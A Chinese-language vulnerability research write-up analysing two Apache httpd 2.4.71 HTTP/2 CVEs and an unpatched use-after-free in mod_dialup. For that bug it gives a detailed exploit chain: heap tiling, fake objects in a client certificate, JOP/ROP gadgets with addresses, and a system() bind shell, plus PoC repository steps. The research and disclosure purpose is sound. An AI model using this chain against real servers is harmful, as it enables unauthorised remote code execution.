# 从两个 HTTP/2 漏洞到一个未授权 RCE：Apache httpd 2.4.71 深入分析

> 实验室环境，所有请求仅访问容器内 `127.0.0.1`。本文包含完整利用细节，仅用于授权的本地安全研究。
>
> **一句话结论**：CVE-2026-137827 与 CVE-2026-130807 在本 lab 中都被证实为可远程触发的内存破坏/DoS，但受 in-flight 请求闸门与 APR 分配器行为限制，未能直接升级为代码执行；沿着 "SUSPENDED 请求绕过 `h2_workers_join`" 的线索，我们在 **stock 的 `modules/test/mod_dialup.c`** 中发现了另一个 UAF，并把它推进到 **TLS+h2 未授权 RCE**（`www-data` 执行任意命令）。该 mod_dialup 问题在最新的 2.4.72 与 trunk 中仍未修复，但 Apache 的 `SECURITY.md` 明确把 `modules/test`（含 `mod_dialup`）列为 **out of scope**；因此我们把它记录为一次 **0day 级发现**，而不是可获得 Apache CVE 的安全漏洞。

---

## 0. 版本、环境与结果

| 项目 | 值 |
|---|---|
| 漏洞版本 | Apache httpd **2.4.71**（`Server version: Apache/2.4.71 (Unix)`） |
| 最新发布 | **2.4.72**，2026-12-09（官方下载页；2.4.72 含两条 CVE 的修复） |
| MPM | event（worker/prefork 对照见下） |
| 协议 | TLS + ALPN h2；另有 h2c 用于 137827 |
| 构建 | Debian 12，APR 1.7.5 + APR-util 1.6.3，`--enable-mpms-shared=all --enable-mods-shared=most`，`-O1 -g`；RCE 环境另加 `MALLOC_ARENA_MAX=1` 与 `setarch -R` |
| 最终结果 | 未授权 RCE：payload 以 `www-data` 执行 `system("/usr/bin/python3 /opt/poc/shell.py")`，在容器内启动 bind shell；PoC 连接后获得交互式 shell。同一链条的早期 proof 变体执行 `id > /rceproof/proof.txt; uname -a >> ...` |

最终交互式 shell（`python3 poc.py --target 127.0.0.1:8443`）：

```
$ id
uid=33(www-data) gid=33(www-data) groups=33(www-data)
$ uname -a
Linux ... x86_64 GNU/Linux
```

早期 proof 变体的证据（`evidence/rce_proof.txt`，由容器内 `www-data` 写出）：

```
uid=33(www-data) gid=33(www-data) groups=33(www-data)
Linux b2c5cb52c148 7.0.0-48-generic #48-Ubuntu SMP PREEMPT_DYNAMIC ... x86_64 GNU/Linux
```

两次验证：一次在 gdb 下（链条调用 `do_system("<cmd>")`，随后 `exit`），一次为**无 gdb 的独立 server**（`setarch -R`，`MALLOC_ARENA_MAX=1`，同一配置），proof 均由 `www-data` 写出；最终仓库镜像用同一链条启动 bind shell 并完成交互式 shell 验证。

---

## 1. CVE-2026-137827：mod_http2 反向 DNS 竞争

### 1.1 影响与触发条件

- 影响版本：2.4.17 – 2.4.71。
- 触发：HTTP/2 请求进入需要**客户端地址反向 DNS** 的路径（`Require host`、`HostnameLookups On` 等），并且并发请求。
- 公告影响：堆内存破坏、子进程崩溃，公告措辞包含 "possibly leading to remote code execution"。

### 1.2 漏洞代码路径

`modules/http2/h2_c2.c`（2.4.71）为每个 HTTP/2 stream 创建一个 secondary `conn_rec`（c2）：

```c
c2 = (conn_rec *) apr_palloc(pool, sizeof(conn_rec));
memcpy(c2, c1, sizeof(conn_rec));     /* 指针字段整体复制 */
c2->master = c1;
c2->pool   = pool;
```

`c2->client_addr` / `c2->local_addr` 与主连接 `c1` 的 `apr_sockaddr_t *` **指向同一个对象**，而该对象的 `pool` 是主连接的 pool。

`Require host` 会走到 `ap_get_remote_host(..., REMOTE_DOUBLE_REV)`，进而：

```c
apr_getnameinfo(&conn->remote_host, conn->client_addr, 0);
```

APR 的 `apr_getnameinfo()` 在解析成功后：

```c
*hostname = sockaddr->hostname = apr_pstrdup(sockaddr->pool, tmphostname);
```

即：**把 PTR 解析结果写回共享的 `apr_sockaddr_t`，并从主连接 pool 分配内存**。多个 h2 worker 线程（每个 stream 一个 c2）可以并发执行这段代码，而 APR 1.7.5 的 pool/allocator 不是线程安全的（`first_avail`、freelist 的读改写没有锁）。并发结果：

- 两个线程可能拿到同一块内存（hostname 指针互相覆盖）；
- allocator 的 freelist 被并发修改，节点重复入链/丢失；
- 后续 MPM 回收连接 pool（`apr_pool_clear()`）时遍历损坏的节点链 → SIGSEGV。

### 1.3 修复 commit / diff

2.4.x 修复：`2bdd1d8a4be2c35a35a0d4267e545e21c10e4571`（PR #1188；trunk `bb505cfe360980fec693c24d326743de1a99ba2e`）。

`h2_c2.c` 新增 `h2_c2_copy_sockaddr()`，把地址对象复制到 **c2 自己的 pool**：

```c
static void h2_c2_copy_sockaddr(apr_sockaddr_t **dst, apr_sockaddr_t *src,
                                apr_pool_t *pool)
{
    if (src == NULL) { *dst = NULL; return; }
#if APR_VERSION_AT_LEAST(1,6,0)
    if (apr_sockaddr_info_copy(dst, src, pool) == APR_SUCCESS)
        return;
#endif
    /* Fallback: duplicate the leading object and retarget its pool. */
    *dst = (apr_sockaddr_t *)apr_pmemdup(pool, src, sizeof(*src));
    (*dst)->pool = pool;
    (*dst)->next = NULL;
    (*dst)->hostname = NULL;
}
```

并在 `memcpy(c2, c1, sizeof(conn_rec));` 之后：

```c
h2_c2_copy_sockaddr(&c2->client_addr, c1->client_addr, pool);
h2_c2_copy_sockaddr(&c2->local_addr,  c1->local_addr,  pool);
```

修复后，`apr_getnameinfo()` 写回的 `hostname` 与分配都落在该 stream 自己的 pool 内，不再跨线程共享主连接 pool 的 allocator。同一批修复还涉及 `mod_remoteip` 在 secondary connection 上的 `r->useragent_addr` 私有化。

### 1.4 lab 复现

- h2c `8080`，`<Location /dns> Require host <长主机名>`。
- 为了让微秒级竞争窗口稳定出现，用 `getnameinfo_sync.so`（LD_PRELOAD）把成功的 `getnameinfo()` 返回对齐到 tick，使同一连接的 40–66 个 worker 同时执行 `apr_pstrdup(sockaddr->pool, ...)`；该 shim 不改变解析结果，只放大时序。
- 结果：2.4.71 在 70 秒内 **58 次 SIGSEGV**；2.4.72 同负载 **0 次**（124,428 请求，0 连接失败）。
- gdb 崩溃点位于 `apr_pool_clear()`（MPM 回收 transaction pool），同时多个 worker 在 `getaddrinfo → ap_get_remote_host` 路径。

### 1.5 为什么没有把 137827 打成 RCE

我们做了完整的分配器审计（`tools/apr_alog_patch.py`：每次 `apr_palloc`、pool create/clear/destroy、线程、CLOCK_MONOTONIC、pool tag 哈希）：

1. **同内容重复分配**：同一连接上所有竞争写者解析的是同一个客户端 IP 的同一个 PTR 名，长度/内容完全相同且不含 NUL；真正的双分配（两个 201 字节串起始地址相同、整段重叠）只能产生内容相同的重复串，无法写入可控数据。
2. **没有跨对象覆盖**：该 pool 在 burst 前只有连接建立对象（conn_rec、conn_config、filters、brigade、h2 conn ctx），burst 期间没有其它大小/内容的分配进入；按 pool incarnation 的严格 claim/last 判据，10 秒 churn（4,252,003 次 palloc、99,771 次 pool create）中只有 49 次 pconf 8 字节分配符合"双用"，且与另一个 incarnation 的地址重叠数为 **0**。
3. **teardown 被 in-flight 请求闸住**：100 ms tick + 提前 15 ms 注入协议级 abort（长度错误的 PING），pool clear 仍发生在字符串 burst 之后；字符串到下一次 clear 的最小间隔 0.925 ms，上一次 clear 到字符串的最小间隔 85.652 ms。
4. 结论：137827 在本环境稳定可触发 **DoS/内存破坏**，但没有"teardown 清空 pool → stale worker 再 pstrdup 进被复用的新连接 pool"的可达路径；RCE 未证实。

---

## 2. CVE-2026-130807：mod_ssl 在 h2 关闭时的 SSL* UAF

### 2.1 影响与触发条件

- 影响版本：2.4.17 – 2.4.71，所有平台。
- 触发：HTTP/2 连接上请求仍在处理时，客户端发送 **TLS 协议错误**（如坏 MAC 记录），主连接线程 shutdown 并释放 SSL*；worker 线程已从 `sslconn->ssl` 取得指针，继续在 mod_ssl 请求 hook 中访问已释放对象。

### 2.2 漏洞代码路径

HTTP/2 请求在 worker 线程的 secondary connection 上处理；mod_ssl 的请求 hook 通过 `r->connection->master` 回退拿到**主连接**的 SSL 状态：

```c
sslconn = myConnConfig(r->connection);
if (!(sslconn && sslconn->ssl) && r->connection->master)
    sslconn = myConnConfig(r->connection->master);
```

`ssl_hook_ReadReq()` / `ssl_hook_Fixup()` 等直接使用 `SSL *ssl = sslconn->ssl;` 并调用 OpenSSL（`SSL_get_servername()`、`SSL_get_version()`、证书/SAN 变量提取等）。

连接关闭路径 `ssl_filter_io_shutdown()`（2.4.71）在 TLS shutdown 后立即释放：

```c
if (sslconn->client_cert) {
    X509_free(sslconn->client_cert);
    sslconn->client_cert = NULL;
}
SSL_free(ssl);
sslconn->ssl = NULL;
filter_ctx->pssl = NULL;
```

此时 worker 线程可能已经取到 `sslconn->ssl`，随后继续访问已释放的 SSL 对象 → **heap-use-after-free**。

### 2.3 修复 commit / diff

2.4.x 修复：`8c197121a5f6eb4471b95ff2871ef4f5dff08c76`（PR #1187；trunk `50ab2d5a138b4f8627b2d7e50dd5558c28589994`）。同一 PR 还包含 CVE-2026-106165 / CVE-2026-121991 的修复。

核心变化（`modules/ssl/ssl_engine_io.c`）：

```c
/* ssl_filter_io_shutdown(): incoming connection */
filter_ctx->pssl = NULL; /* filters stop using it */
if (c->outgoing) {
    /* proxy/outgoing: no h2 worker threads -> free immediately as before */
    if (sslconn->client_cert) { X509_free(...); sslconn->client_cert = NULL; }
    SSL_free(ssl);
    sslconn->ssl = NULL;
}
/* incoming: defer SSL_free()/X509_free() to the connection pool cleanup */
```

```c
static apr_status_t ssl_io_filter_cleanup(void *data)
{
    ssl_filter_ctx_t *filter_ctx = data;
    SSLConnRec *sslconn = filter_ctx->config;

    if (filter_ctx->pssl) {
        SSL_free(filter_ctx->pssl);
        sslconn->ssl = filter_ctx->pssl = NULL;
    }
    else if (sslconn && sslconn->ssl) {
        if (sslconn->client_cert) { X509_free(...); sslconn->client_cert = NULL; }
        SSL_free(sslconn->ssl);
        sslconn->ssl = NULL;
    }
    return APR_SUCCESS;
}
```

修复后：入站连接 shutdown 时只做 TLS shutdown，`sslconn->ssl` 保持指向已 shutdown 但仍分配的对象；`filter_ctx->pssl` 清空以阻止过滤器继续使用；真正的释放延迟到连接 pool 销毁（此时所有 h2 worker 已结束）。

### 2.4 lab 复现

- TLS 8443 + ALPN h2；客户端突发请求后注入坏 MAC TLS 记录，触发主连接 shutdown。
- gdb 让 worker 停在 `ssl_hook_Fixup`（已执行 `ssl = sslconn->ssl`），由该请求的 `r->connection->master` 遍历真实连接 filter 链找到 `ssl_filter_ctx_t`，调用真实的 `ssl_filter_io_shutdown()` 执行 `SSL_free()`，再让 worker 继续。
- ASan（httpd + OpenSSL 均插桩）报告：

```
ERROR: AddressSanitizer: heap-use-after-free on address 0x624000252130
READ of size 8 thread T4
    #0 SSL_get_servername            libssl ssl_lib.c:2827
    #1 ssl_hook_Fixup                ssl_engine_kernel.c:1378
freed by thread T4 here:
    #2 SSL_free                      ssl_lib.c:1270
    #3 ssl_filter_io_shutdown        ssl_engine_io.c:1162
```

- 2.4.72 对照：同一断点/指针，函数返回后 ASan shadow byte 为 `0x00`（未释放，延迟到 pool cleanup）。

### 2.5 为什么没有把 130807 打成 RCE

1. **UAF 窗口太窄且被闸门包住**：真实窗口是 `ssl = sslconn->ssl` 到 SSL 调用之间的几条指令。先用 DNS shim 把 worker 停在 `getnameinfo`（fixup 之前）再发坏记录，worker 恢复后拿到的是 NULL（shutdown 已把 `sslconn->ssl` / `filter_ctx->pssl` 置空）；改为在 `SSL_get_servername` 上 park 400 ms，坏 TLS 记录、立即关闭、RST_STREAM 三种方式下，`SSL_free` 总是在两次 parked 调用**结束之后**发生（例如 gss-enter 后约 834 ms 才 free）。
2. **MPM/代码层面的闸门与 MPM 无关**：`h2_session_pre_close → session_cleanup → h2_mplx_c1_destroy` 先等 `m->shold` 清空，再调 `h2_workers_join()`；后者在 `conns_active > 0` 时等待，而 `conns_active` 只在 `h2_c2_process()` 返回后递减（`ssl_hook_Fixup` 在其中执行）。已建立连接的 `SSL_free` 只出现在 output filter 的 EOC 或连接 pool cleanup，都在 pre_close/teardown 之后。
3. **实测对照**：worker MPM 下 `SSL_free` 仍发生在 parked hook 之后；prefork MPM 不提供 ALPN h2（`BAD_EXTENSION`），该路径不存在。
4. 结论：130807 是确定性的 UAF，但自然触发只能落在 DoS/内存破坏；在本环境无法把释放移入 worker 的几条指令窗口，未证实 RCE。

---

## 3. 转折：SUSPENDED 请求、`h2_workers_join` 与新 UAF

137827/130807 的 RCE 推进都卡在"连接 teardown 必须等 in-flight 请求结束"。我们转而核查 **SUSPENDED 请求**：

- handler 返回 `SUSPENDED` 后，`ap_process_async_request()` 提前返回，`h2_c2_process()` 随之返回，`conns_active` 递减；`h2_workers_join()` 不再等待该请求。
- 随后 mplx/transit/c2/request pool 树（以及主连接 pool 和 SSL）可以在模块仍持有 `request_rec` 时被销毁。
- 这给出了一个新的 **request-pool UAF**，但它不是"SSL_free 先于 fixup"的窗口（fixup 在 handler 之前已经执行）。

本 build 没有能 suspend 客户端请求的 stock 模块（mod_lua 的协程只用于 filter，mod_serf 未编译）。但 httpd 源码自带 `modules/test/mod_dialup.c`：它就是一个 stock suspend 模块。

### 3.1 mod_dialup 的 vulnerable code

`dialup_handler()`：

```c
db = apr_palloc(r->pool, sizeof(dialup_baton_t));
db->bb = apr_brigade_create(r->pool, r->connection->bucket_alloc);
db->tmpbb = apr_brigade_create(r->pool, r->connection->bucket_alloc);
e = apr_brigade_insert_file(db->bb, fd, 0, r->finfo.size, r->pool);
...
db->bytes_per_second = dcfg->bytes_per_second;
db->r = r;
db->fd = fd;
status = dialup_send_pulse(db);
...
ap_mpm_register_timed_callback(apr_time_from_sec(1), dialup_callback, db);
return SUSPENDED;
```

`dialup_callback()`：

```c
static void dialup_callback(void *baton)
{
    dialup_baton_t *db = (dialup_baton_t *)baton;

    apr_thread_mutex_lock(db->r->invoke_mtx);
    status = dialup_send_pulse(db);

    if (status == SUSPENDED) {
        ap_mpm_register_timed_callback(apr_time_from_sec(1), dialup_callback, baton);
    }
    else if (status == DONE) {
        apr_thread_mutex_unlock(db->r->invoke_mtx);
        ap_finalize_request_protocol(db->r);
        ap_process_request_after_handler(db->r);
        return;
    }
    else {
        ap_log_rerror(..., db->r, ...);
        db->r->status = HTTP_OK;
        ap_die(status, db->r);
    }
    apr_thread_mutex_unlock(db->r->invoke_mtx);
}
```

关键点：

- **没有 pool cleanup / pre-cleanup 取消或失效化定时回调**；`ap_mpm_register_timed_callback()` 也没有提供 cancel handle。
- 客户端 abort/连接关闭后，request pool（含 `dialup_baton_t` 和 `request_rec`）被销毁；1 秒后的 timed callback 仍然运行，首先就解引用 `db->r->invoke_mtx`。
- `dialup_send_pulse()` 里的 `db->r->connection->aborted` 检查同样先解引用 `db->r`，不能避免 UAF。

远程可达性（lab 已验证）：加载 `mod_dialup` 并配置 `ModemStandard V.21` 后，未认证 TLS+h2 `GET /slow.txt` + 客户端断开即可触发；无 access-log 记录，约 1–6 秒后子进程 SIGSEGV；gdb 栈为 `dialup_callback → apr_thread_mutex_lock(db->r->invoke_mtx)`。

### 3.2 这是 0day 吗？——严格判定

我们核实的版本/公开状态：

- **2.4.72 是当前最新发布**（2026-12-09，官方下载页）。
- 2.4.71、2.4.72 与 2.4.x 分支的 `modules/test/mod_dialup.c` **完全相同**；upstream trunk 比 2.4.72 多了 `ap_mpm_query(AP_MPMQ_CAN_SUSPEND)` / `ap_mpm_resume_suspended()` 等改动，但**仍没有注册 pool cleanup 来取消定时回调**。
- 该文件最近的提交是 2026-09-17（PR #183，仅日志改进），历史上没有针对 abort UAF 的修复提交。
- Apache 2.4 安全公告页没有 `mod_dialup` 条目；GitHub issues 只有 #183（日志改进）；Bugzilla 需要登录，未能完整检索；NVD 检索页未返回有效结果。

但 Apache 的 `SECURITY.md` 明确写着：

> **### Debugging, example and experimental modules**
> The following are out of scope **regardless of build configuration**:
> `mod_bucketeer`, `mod_dumpio`, `mod_firehose`, `mod_log_debug`,
> `mod_echo`, **`mod_dialup`**, `mod_noloris`, `mod_serf`, and all modules
> under `modules/examples` and `modules/test`.

并且 `modules/test/config.m4` 中该模块的默认构建选择是 `maybe-all`（标准 `most` 构建不包含；需要 `--enable-dialup` 或 `all/reallyall`），默认 httpd.conf 也不加载。Debian trixie 的 `apache2-bin` 确实打包了 `mod_dialup.so`，但同样不默认启用。

**判定**：

- 从"**未公开报告、最新 release 与 trunk 均未修复的 stock 模块 UAF**"角度，这是一次 **0day 级发现**；我们也在 lab 中把它完整利用到了 RCE。
- 但**它不是 Apache 安全范围内的 0day/可获 CVE 的漏洞**：上游明确将 `modules/test`（含 `mod_dialup`）排除在安全模型之外，且模块默认不构建/不加载。
- 因此正确的披露方式是：作为**普通 bug**（Bugzilla）反馈，或通知实际打包该模块的发行版（如 Debian）；**不应**把它作为安全漏洞发到 `security@apache.org`，也不应在公开文章中把它描述成"Apache 未修复的安全 0day"。

---

## 4. 未授权 RCE：完整利用链

### 4.1 前提

- `mod_dialup` 已加载，`<Location /slow.txt> ModemStandard V.21`；
- TLS 8443 + ALPN h2；`SSLVerifyClient optional` + lab CA（客户端证书承载 payload）；
- `H2StreamTimeout 2`、`LimitRequestFields 2000`；
- 容器 `MALLOC_ARENA_MAX=1`（worker 线程共用主 arena，请求池/证书数据落在 0x5555 可编码区）；
- `setarch -R` 关闭 ASLR（固定 libc 基址与 payload 副本地址）；
- victim 文件 `slow.txt` 为 8192 字节。

### 4.2 触发解耦：流超时 + PING

1. 客户端在 TLS+h2 连接上发送 victim `GET /slow.txt`（带 3608 字节 `v-pad`）。mod_dialup 返回 `SUSPENDED`，注册 1 秒定时回调。
2. 0.4 秒后发送 spray `GET /index.html`。它被排队在 victim stream 之后。
3. `H2StreamTimeout 2` 让 server 在 **2 秒左右自行 reset** suspended victim stream——此时连接仍然打开；排队的 spray 被处理，其 request pool 从同一 per-connection mplx allocator 复用了 victim 被释放的 memnode。
4. 3 秒时客户端发送 h2 PING，唤醒连接 worker；下一个定时回调在 **约 4 秒** 运行——连接还开着，不再与 teardown 竞争。

这一步把原本"close 时 free/reclaim/callback 三者竞争"变成了确定性时序。

### 4.3 伪造 freed baton：slot tiling

被复用的 `dialup_baton_t` 布局：

```
baton+0x00  bytes_per_second
baton+0x08  request_rec *r
baton+0x10  apr_file_t *fd
baton+0x18  apr_bucket_brigade *bb
baton+0x20  apr_bucket_brigade *tmpbb
```

spray 发送 1000 个**唯一 header**（`x000..x999`），每个 value 是 6 字节 payload 指针：

```
E = 0x5555557da8f4   ->  f4 a8 7d 55 55 55   (最终固定材料镜像；原始 lab 为 0x5555557da7d4)
```

mod_http2 把每个 value 复制成 7 字节字符串（`apr_pstrndup`），8 字节对齐；由于 header name 也在同一 pool 分配，value 的实际间隔是 16 字节。若 baton 起点落在 value slot 前 8 字节的位置，则：

```
baton+0x08 (r)  -> slot k+1 的值 = E
baton+0x18 (bb) -> slot k+2 的值 = E
```

即 `db->r = db->bb = E`，并且 baton+0x0E 的字符串 NUL 提供指针高字节 0，得到 canonical 的 `0x00005555557da8f4`。

victim 的 `v-pad`（3608 字节；相对 3600 偏移 8 字节，把 r/bb 从 header-name slot 移到 value slot）把 baton 在节点内的位置移到 tiled 窗口内。gdb/实测该回调：

```
CB baton=0x555555801d88 bps=0x32363158 r=0x5555557da7d4 bb=0x5555557da7d4
rbytes=d4a77d5555550000
```

（以上为原始 lab 的 gdb 记录；最终固定材料镜像的回调为 `r=bb=0x5555557da8f4`。）

### 4.4 payload：客户端证书扩展里的 fake 对象

payload 放在 lab CA 签发的客户端证书的非 critical 扩展 `1.3.6.1.4.1.99999.1`（原始 OCTET STRING，可含任意字节，包括 0x7f/NUL）。`E` 是该字节串在 0x5555 arena 中的副本地址。下面给出的绝对地址（`0x5555557da7d4`，副本 `0x5555557db1eb`）来自最初的 proof 变体 lab 镜像；最终固定 TLS 材料的仓库镜像重新校准为 `E=0x5555557da8f4`，命令改为 `/usr/bin/python3 /opt/poc/shell.py`，布局与链条不变（见 §5.4）。布局（偏移相对 E）：

| 偏移 | 内容 |
|---|---|
| `0x000` | fake `request_rec`（pool=E+0x2e0; connection=E+8; server=0; main=0; status=0; eos_sent=0; output_filters=E+0x6e0; invoke_mtx=0x5555555f8410） |
| `0x2e0` | fake `apr_pool_t`（active=E+0x358; cleanups 由 `apr_brigade_create` 注册） |
| `0x358` | fake memnode（first_avail=E+0x380; endp=E+0x580） |
| `0x380` | pool 分配区（brigade + cleanup） |
| `0x580` | fake `apr_bucket_alloc_t`（freelist=E+0x5a0） |
| `0x5a0/0x640` | 两个 `node_header_t`（size=0xa0），供 EOS bucket 分配 |
| `0x6e0` | fake `ap_filter_t` F（frec=E+0x708; ctx=E+0x740; r=NULL） |
| `0x708` | frec + ROP 链（frec 实际在 `0x70c`，见对齐） |
| `0x748` | C2：`[C2+0x18]=ret` |
| `0x768` | 命令串 |
| `0x800` | marker（用于测量副本地址） |

关键设计：

- `E+8 = E+8`（fake connection 自指），因此 `APR_BRIGADE_EMPTY(db->bb=E)` 为真（`*(E+8)==E+8`），`dialup_send_pulse()` 直接返回 `DONE`。
- `conn_rec` 与 `request_rec` 重叠：`conn->keepalive` 在 `E+0xa8 = AP_CONN_CLOSE`，使 `ap_discard_request_body()` 立即返回；`conn->bucket_alloc` 在 `E+0x88 = E+0x580`。
- `end_output_stream()` 用 fake pool（`E+0x2e0`）和 fake bucket allocator（`E+0x580`）建 brigade/EOS bucket，然后 `ap_pass_brigade(E->output_filters=F, bb)`。
- `ap_pass_brigade` 生成的代码是：

```
mov (%rdi),%rax        ; rax = F->frec = R
call *0x8(%rax)        ; call [R+8] = out_func
```

因此 `rax = R`（frec，完全可控），`rdi = F`，`rsi = bb`。

### 4.5 JOP + ROP

`out_func` 指向 libc 中的 gadget：

```
0x13a12c: push %rax
          pop  %rsp          ; rsp = R
          lea  0x48(%rax),%rsi
          mov  0x8(%rdi),%rax ; rax = F->ctx = C2
          jmp  *0x18(%rax)    ; jmp [C2+0x18] = ret
```

`[C2+0x18]` 放一个裸 `ret`（`0x278d7`），它从新的栈 R 弹出第一个 qword：

```
[R+0x00] = add rsp,8; ret   (0x278d3)
[R+0x08] = JOP gadget       (0x13a12c，也是 out_func)
[R+0x10] = pop rdi; ret     (0x277e5)
[R+0x18] = cmd_ptr
[R+0x20] = system           (0x4c490)
[R+0x28] = exit             (0x3e680)
```

执行流：

```
ret -> add rsp,8 (跳过 [R+8]) -> pop rdi (rdi=cmd) -> system(cmd) -> exit
```

本镜像 libc 基址 `0x7ffff7cdf000`，因此：

| 符号/gadget | 运行时地址 |
|---|---|
| `system` | `0x7ffff7d2b490` |
| `exit` | `0x7ffff7d1d680` |
| JOP `0x13a12c` | `0x7ffff7e1912c` |
| `add rsp,8;ret` `0x278d3` | `0x7ffff7d068d3` |
| `ret` `0x278d7` | `0x7ffff7d068d7` |
| `pop rdi;ret` `0x277e5` | `0x7ffff7d067e5` |
| pconf allocator mutex | `0x5555555f8410` |

### 4.6 栈对齐（关键细节）

第一次成功调用 system 时曾在 `do_system` 的 `movaps %xmm0,0x50(%rsp)`（旧地址 `0x7ffff7d2a173`，本镜像对应 `0x7ffff7d2b173`，system.c:148）崩溃：frec/chain 的地址 `R = E+0x708` 使 `R % 16 == 12`，system 入口 `rsp % 16 == 4`。把 frec 移到 `E+0x70c` 后 `R % 16 == 0`，system 入口 `rsp % 16 == 8`，链条正常执行。

最终 gdb/实测证据：

```
CB baton=0x555555801d88 r=0x5555557da7d4 bb=0x5555557da7d4
...
cb->do_system (line=<E+0x768> "id > /rceproof/proof.txt ...")
```

以上为早期 proof 变体镜像的证据；最终仓库镜像的同一断点显示 `r=bb=0x5555557da8f4`，
`do_system` 参数为 `/usr/bin/python3 /opt/poc/shell.py`。最终交互式 shell 的输出：

```
$ id
uid=33(www-data) gid=33(www-data) groups=33(www-data)
$ uname -a
Linux 4a8092b28543 7.0.0-48-generic ... x86_64 GNU/Linux
```

### 4.7 为什么能稳定

- `H2StreamTimeout=2` + PING 把 free/reclaim 与回调解耦；
- tiling 用 1000 个 slot 覆盖 baton 落点（value 间隔 16 字节，baton 起点稳定在 ≡8 mod 16）；
- `v-pad` 把 baton 移到 tiled 窗口；
- 证书 payload 在固定的 0x5555 副本地址，且 `filter`/`pool`/`bucket` 的运行时指针都由 `E` 计算；
- `setarch -R` + 固定 base/libc 版本使地址可复现。

### 4.8 局限

- 依赖 `MALLOC_ARENA_MAX=1`、`H2StreamTimeout 2`、`LimitRequestFields 2000`、ASLR off、lab CA 客户端证书；
- 目标必须显式加载 `mod_dialup` 并配置 `ModemStandard`；
- 固定地址是针对本 Docker 镜像校准的；换 base/libc/config 需重新校准（见 §5.4）；
- 裸 UAF（远程 DoS）只需要模块+配置；RCE 需要上述额外条件。

---

## 5. 复现仓库

### 5.1 结构

```
.
├── Dockerfile          # httpd 2.4.71 + APR 1.7.5 + mod_dialup_probe + certs
├── run.sh              # build + start vulnerable httpd + export client cert
├── poc.py -> poc/poc.py    # entry: --target, exploit + shell relay
├── poc/
│   ├── poc.py              # TLS+h2 client (victim + tiling spray + PING)
│   ├── shell.py            # payload-started bind shell on :4444
│   ├── gen_payload.py      # fake request/pool/bucket/filter/JOP/ROP payload
│   ├── mod_dialup_probe.c  # stock mod_dialup + stderr prints
│   └── apr_alog_patch.py   # build-time APR allocation logging patch
├── tls/                # fixed CA/server/client keys+certs (stable base)
├── client-certs/       # client cert/key exported by run.sh at runtime
├── config/httpd.conf   # H2StreamTimeout 2, LimitRequestFields 2000, vhost
├── evidence/rce_proof.txt
├── docs/research-log.md    # 完整实验记录（负结果、审计、调试）
└── blog.md
```

### 5.2 运行

```bash
./run.sh
python3 poc.py --target 127.0.0.1:8443
```

`run.sh` 只构建镜像、用 `--security-opt seccomp=unconfined`（setarch 需要）和
`-e MALLOC_ARENA_MAX=1` 启动 server，发布 `127.0.0.1:8443`（https/h2）与
`127.0.0.1:4444`（bind shell），并把镜像内的客户端证书导出到 `client-certs/`；
它不执行 PoC。随后运行 PoC；利用成功后它连接 bind shell 并把 stdio 转发到终端。
停止/重置：`./run.sh stop`。

若当前激活的 venv 缺少 `h2`，`run.sh` 会自动挑选带 `h2` 的解释器（通常是
`/usr/bin/python3`）并在输出中打印完整命令；也可以 `python3 -m pip install h2`。

### 5.3 期望输出

```
[*] target 127.0.0.1:8443, payload E=f4a87d555555
...
[+] shell connected; type commands, Ctrl-D / exit to quit
/bin/sh: 0: can't access tty; job control turned off
$ id
uid=33(www-data) gid=33(www-data) groups=33(www-data)
$ uname -a
Linux ... x86_64 GNU/Linux
$ exit
[+] shell closed
```

早期 proof 变体则输出 `proof/proof.txt`（`uid=...`/`uname -a`）。

### 5.4 重新校准（换 base/build 时）

PoC 的两个常量是镜像相关的：

- libc 基址（`poc/gen_payload.py` 的 `LIBC`）：在 server 进程里 `p system` / `info sharedlibrary` 测得；
- payload 副本地址（`gen_payload.py --base` 与 `poc/poc.py` 的 `E`）：用带 marker 的证书跑一次，在 `dialup_callback` 处扫描 `TILEPAYLOADMARKER`（偏移 0x800），命中地址减 0x800 即副本基址；重新生成/签发证书后重跑。

`docs/research-log.md` 保留了完整的 gdb 脚本、地址推导和失败路径。

最终固定 TLS 材料的仓库镜像校准值：`E=0x5555557da8f4`、`LIBC=0x7ffff7cdf000`
（`system=0x7ffff7d2b490`）、`v-pad=3608`。早期 proof 变体 lab 镜像为
`E=0x5555557da7d4`。`tls/` 固定了 CA/服务器/客户端密钥与证书尺寸（证书用固定
serial 签发），因此 `E` 在重建后保持稳定；仍建议换 base/build 后复测一次。

---

## 6. 修复建议与披露

### 6.1 mod_dialup（本 lab 发现的 UAF）

- 在 request pool 上注册 cleanup/pre-cleanup，把 baton 标记为失效（例如 `db->r = NULL` 或 `db->dead = 1`），callback 在解引用前检查标志；
- 或在连接关闭时取消已注册的 timed callback（当前 `ap_mpm_register_timed_callback` 没有 cancel handle，需要在 MPM/模块层增加生命周期管理）；
- 让 callback 在 `db->r` 失效后不再触碰 `db->r`/`db->bb`/`invoke_mtx`；`dialup_send_pulse` 的 `aborted` 检查必须在取得安全引用之后；
- 对测试模块，至少在上游文档中明确"不要在客户端可 abort 的生产路径使用"。

### 6.2 披露渠道

- **不要**把 mod_dialup 作为安全漏洞发到 `security@apache.org`：`SECURITY.md` 明确 out-of-scope；
- 如需修复：提交普通 Bugzilla bug（描述 UAF、复现、建议），或通知实际打包 `mod_dialup.so` 的发行版（Debian `apache2-bin`）；
- 本 lab 的两个 CVE（137827/130807）已有官方修复（2.4.72），不在本文重复披露。

### 6.3 关于 "0day" 的最终表述

> 我们发现了一个在 Apache httpd 最新发布 2.4.72 与 trunk 中仍未修复的 stock 测试模块 UAF，并在 lab 条件下完成了未授权 RCE。它是一次 **0day 级的技术发现**，但 **不是 Apache 安全范围内的 0day**：上游 `SECURITY.md` 明确把 `modules/test`（含 `mod_dialup`）排除在安全模型之外，模块默认不构建、不加载。我们据此选择普通 bug/发行版渠道，而不是申请 CVE 或将其描述为"Apache 未修复的安全漏洞"。

---

## 7. 参考

- Apache HTTP Server 2.4.72 下载页（最新发布，2026-12-09）：<https://httpd.apache.org/download.cgi>
- Apache 2.4 安全公告：<https://httpd.apache.org/security/vulnerabilities_24.html>
- Apache httpd `SECURITY.md`（out-of-scope 列表）：<https://github.com/apache/httpd/blob/trunk/SECURITY.md>
- 2.4.x 修复：
  - CVE-2026-137827：`2bdd1d8a4be2c35a35a0d4267e545e21c10e4571`（PR #1188）
  - CVE-2026-130807：`8c197121a5f6eb4471b95ff2871ef4f5dff08c76`（PR #1187）
- 源码：`modules/http2/h2_c2.c`、`modules/ssl/ssl_engine_io.c`、`modules/test/mod_dialup.c`
- 本仓库：`docs/research-log.md`（完整实验记录）、`evidence/rce_proof.txt`、`config/httpd.conf`、`poc/`

---

## 附录 A：关键地址与偏移（最终固定材料镜像；原始 lab 值见 §4）

```
